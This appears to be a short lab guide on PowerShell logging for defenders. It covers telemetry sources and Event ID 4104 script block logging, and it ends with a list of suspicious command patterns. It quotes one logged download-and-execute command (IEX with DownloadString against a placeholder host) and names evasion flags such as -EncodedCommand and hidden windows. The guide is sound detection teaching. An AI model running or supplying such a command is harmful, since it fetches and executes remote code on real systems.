# PowerShell Logging Guide

PowerShell is a legitimate administration tool and a common attacker tool.

## Useful Evidence

Common PowerShell telemetry:

- Process creation logs
- Command line arguments
- PowerShell Operational logs
- Script block logging
- Module logging
- EDR behavioral detections

## Event ID 4104

When Script Block Logging is enabled, PowerShell can log script content using Event ID `4104` in the PowerShell Operational log.

In this lab, `4104` style events show:

```text
IEX (New-Object Net.WebClient).DownloadString('https://example-update.test/stage.ps1')
```

This matters because the command line may be encoded, but script block evidence can show decoded behavior.

## Suspicious Patterns

Treat these as high-interest signals:

- `IEX`
- `DownloadString`
- `WebClient`
- `Invoke-WebRequest`
- `-EncodedCommand`
- `-ExecutionPolicy Bypass`
- `-WindowStyle Hidden`
- Script execution from `%TEMP%`

## Analyst Note

Do not alert only on the word `PowerShell`. Alert on behavior and context.
